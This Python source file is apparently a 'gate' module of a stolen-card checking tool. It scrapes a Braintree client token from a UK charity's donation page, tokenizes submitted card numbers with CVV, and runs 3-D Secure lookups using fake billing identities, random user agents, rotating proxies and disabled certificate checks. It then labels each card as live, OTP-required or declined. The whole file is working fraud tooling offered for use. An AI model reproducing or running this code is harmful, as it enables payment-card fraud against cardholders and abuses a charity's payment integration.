"""braintree_vbv.py — Braintree 3DS2 (VBV) Gateway — standalone."""

import re
import json
import uuid
import random
import base64
import logging

import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from faker import Faker
    _fake = Faker()
except Exception:
    _fake = None

from gates.luma import (
    get_available_proxy, release_proxy, get_proxy_display_name,
    format_proxy_for_requests, get_cached_bin_info,
)

logger = logging.getLogger(__name__)

BRAINTREE_GRAPHQL = "https://payments.braintree-api.com/graphql"
BRAINTREE_API = "https://api.braintreegateway.com"
SITE_URL = "https://cllsupport.org.uk"
DONATE_URL = f"{SITE_URL}/donate/"

STATUS_MAP = {
    "authenticate_successful": ("approved", "CHARGE", "PASSED"),
    "authenticate_attempt_successful": ("approved", "CHARGE", "PASSED"),
    "challenge_required": ("approved", "OTP", "OTP_REQUIRED"),
    "authenticate_frictionless_failed": ("approved", "OTP", "OTP_REQUIRED"),
    "lookup_card_error": ("declined", "DECLINED", "NOT_ENROLLED"),
    "authenticate_rejected": ("declined", "DECLINED", "NOT_ENROLLED"),
    "authenticate_unavailable": ("declined", "DECLINED", "NOT_ENROLLED"),
    "authenticate_error": ("declined", "ERROR", "FAILED"),
    "lookup_error": ("declined", "DECLINED", "FAILED"),
    "no_response": ("declined", "DECLINED", "FAILED"),
}


def _ua():
    if _fake:
        try:
            return _fake.user_agent()
        except Exception:
            pass
    return random.choice([
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
    ])


def _extract_auth(proxy_str=None):
    """استخراج التوكن — Direct لو مفيش بروكسي، وإلا يمر بالبروكسي."""
    try:
        session = requests.Session()
        session.verify = False
        session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 (KHTML, like Gecko) "
                          "Chrome/148.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "en-GB,en;q=0.9",
        })
        if proxy_str:
            try:
                p = format_proxy_for_requests(proxy_str)
                if p:
                    session.proxies.update(p)
            except Exception:
                pass
        r = session.get(DONATE_URL, timeout=20)
        m = re.search(r'name="clientToken"\s+value="([^"]+)"', r.text)
        if not m:
            m = re.search(r'var\s+wc_braintree_client_token\s*=\s*\["(.*?)"\]', r.text)
        if not m:
            logger.error(f"[braintree_vbv] no clientToken | HTTP {r.status_code} | len={len(r.text)}")
            return None, None
        decoded = base64.b64decode(m.group(1)).decode("utf-8")
        data = json.loads(decoded)
        auth = data.get("authorizationFingerprint")
        merch = data.get("merchantId")
        if auth and merch:
            logger.info("[braintree_vbv] auth extracted OK (direct)")
            return auth, merch
        return None, None
    except Exception as e:
        logger.error(f"[braintree_vbv] extract auth failed: {e}")
        return None, None
def _tokenize(session, auth, cc, mm, yy, cvv):
    try:
        if len(yy) == 2:
            yy = "20" + yy
        query = (
            "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {"
            " tokenizeCreditCard(input: $input) { token creditCard { bin brandCode last4 } } }"
        )
        variables = {"input": {
            "creditCard": {"number": cc, "expirationMonth": mm,
                           "expirationYear": yy, "cvv": cvv},
            "options": {"validate": False},
        }}
        headers = {
            "User-Agent": _ua(),
            "Accept": "application/json",
            "Authorization": f"Bearer {auth}",
            "Braintree-Version": "2018-05-10",
            "Content-Type": "application/json",
        }
        body = {
            "clientSdkMetadata": {"source": "client", "integration": "custom",
                                  "sessionId": str(uuid.uuid4())},
            "query": query, "variables": variables,
            "operationName": "TokenizeCreditCard",
        }
        r = session.post(BRAINTREE_GRAPHQL, headers=headers, json=body, timeout=30)
        data = r.json()
        if "errors" in data:
            return None, None, data["errors"][0].get("message", "Unknown")
        card = data["data"]["tokenizeCreditCard"]
        return card["token"], card["creditCard"], None
    except Exception as e:
        return None, None, str(e)


def _lookup_3ds(session, auth, merch, token, cc):
    try:
        url = (f"{BRAINTREE_API}/merchants/{merch}/client_api/v1/"
               f"payment_methods/{token}/three_d_secure/lookup")
        payload = {
            "amount": "1.00",
            "browserColorDepth": 24, "browserJavaEnabled": False,
            "browserJavascriptEnabled": True, "browserLanguage": "en-GB",
            "browserScreenHeight": 800, "browserScreenWidth": 360,
            "browserTimeZone": -180, "deviceChannel": "Browser",
            "additionalInfo": {
                "ipAddress": (_fake.ipv4() if _fake else "8.8.8.8"),
                "billingLine1": "New York", "billingCity": "New York",
                "billingState": "NY", "billingPostalCode": "10080",
                "billingCountryCode": "US", "billingPhoneNumber": "998773772",
                "billingGivenName": "John", "billingSurname": "Doe",
                "email": f"john{random.randint(100, 999)}@gmail.com",
            },
            "bin": cc[:6],
            "dfReferenceId": f"0_{uuid.uuid4()}",
            "clientMetadata": {
                "requestedThreeDSecureVersion": "2",
                "sdkVersion": "web/3.115.1",
                "cardinalDeviceDataCollectionTimeElapsed": random.randint(400, 2000),
                "issuerDeviceDataCollectionTimeElapsed": random.randint(800, 5000),
                "issuerDeviceDataCollectionResult": True,
            },
            "authorizationFingerprint": auth,
            "braintreeLibraryVersion": "braintree/web/3.115.1",
            "_meta": {
                "merchantAppId": "cllsupport.org.uk",
                "platform": "web", "sdkVersion": "3.115.1",
                "source": "client", "integration": "custom",
                "integrationType": "custom", "sessionId": str(uuid.uuid4()),
            },
        }
        headers = {"User-Agent": _ua(), "Accept": "application/json",
                   "Content-Type": "application/json"}
        r = session.post(url, headers=headers, json=payload, timeout=45)
        if r.status_code in (200, 201) and r.text.strip():
            return r.json()
        return {}
    except Exception:
        return {}


def _parse_status(lookup):
    try:
        return lookup["paymentMethod"]["threeDSecureInfo"]["status"]
    except Exception:
        s = json.dumps(lookup)
        for code in STATUS_MAP:
            if code in s:
                return code
    return "no_response"


def _get_enrolled(lookup):
    try:
        e = lookup["paymentMethod"]["threeDSecureInfo"]["enrolled"]
        return {"Y": "ENROLLED", "N": "NOT_ENROLLED", "U": "UNKNOWN"}.get(e, "UNKNOWN")
    except Exception:
        return "UNKNOWN"


def braintree_vbv(ccx, proxy_str=None):
    """Braintree 3DS2 (VBV) checker — MONTANA-compatible dict return."""
    using_default_proxy = False
    # proxy_str = "" → Direct إجباري (لا تجيب بروكسي)
    if proxy_str == "":
        proxy_str = None
    elif not proxy_str:
        proxy_str = get_available_proxy(ip_only=True)
        using_default_proxy = True

    proxy_display = get_proxy_display_name(proxy_str) if proxy_str else "Direct"

    try:
        parts = ccx.strip().replace('/', '|').split('|')
        if len(parts) < 4:
            return {"status": "declined", "message": "INVALID_FORMAT",
                    "result_type": "ERROR", "card_info": {}, "proxy_ip": proxy_display}

        cc = parts[0].strip()
        mm = parts[1].strip().zfill(2)
        yy = parts[2].strip()
        cvv = parts[3].strip()

        try:
            bin_info = get_cached_bin_info(cc)
            card_info = {
                "scheme": bin_info.get("brand", "Unknown"),
                "type": bin_info.get("type", "Unknown"),
                "country_full_name": bin_info.get("country_name", "Unknown"),
                "country_flag": bin_info.get("country_flag", "🌍"),
                "country_code_2_char": bin_info.get("country_code", ""),
                "bank_name": bin_info.get("bank", "Unknown"),
                "level": bin_info.get("level", "Unknown"),
                "bin_format": bin_info.get("bin_format", f"{cc[:6]} - Unknown"),
            }
        except Exception:
            card_info = {}

        # استخراج Auth — بياخد البروكسي لو موجود
        auth, merch = _extract_auth(proxy_str)

        # بعد ما جبنا التوكن، نعمل session نظيفة لكل حاجة تانية
        session = requests.Session()
        session.verify = False
        if proxy_str:
            try:
                p = format_proxy_for_requests(proxy_str)
                if p:
                    session.proxies.update(p)
            except Exception:
                pass
        if not auth or not merch:
            return {"status": "declined", "message": "AUTH_EXTRACT_FAILED",
                    "result_type": "ERROR", "card_info": card_info,
                    "proxy_ip": proxy_display}

        token, bt_card_info, err = _tokenize(session, auth, cc, mm, yy, cvv)
        if not token:
            return {"status": "declined", "message": err or "TOKEN_FAILED",
                    "result_type": "DECLINED", "card_info": card_info,
                    "proxy_ip": proxy_display}

        if bt_card_info:
            card_info["scheme"] = bt_card_info.get("brandCode", card_info.get("scheme", "Unknown"))
            card_info["bin"] = bt_card_info.get("bin", cc[:6])

        lookup = _lookup_3ds(session, auth, merch, token, cc)
        result_code = _parse_status(lookup)
        gateway_status, result_type, display = STATUS_MAP.get(
            result_code, ("declined", "DECLINED", "FAILED")
        )
        enrolled = _get_enrolled(lookup)

        return {
            "status": gateway_status,
            "message": f"{display} | {enrolled}",
            "result_type": result_type,
            "card_info": card_info,
            "proxy_ip": proxy_display,
            "enrolled": enrolled,
        }
    except Exception as e:
        logger.error(f"[braintree_vbv] error: {e}")
        return {"status": "declined", "message": str(e)[:120],
                "result_type": "ERROR", "card_info": {},
                "proxy_ip": proxy_display}
    finally:
        if proxy_str and using_default_proxy:
            try:
                release_proxy(proxy_str)
            except Exception:
                pass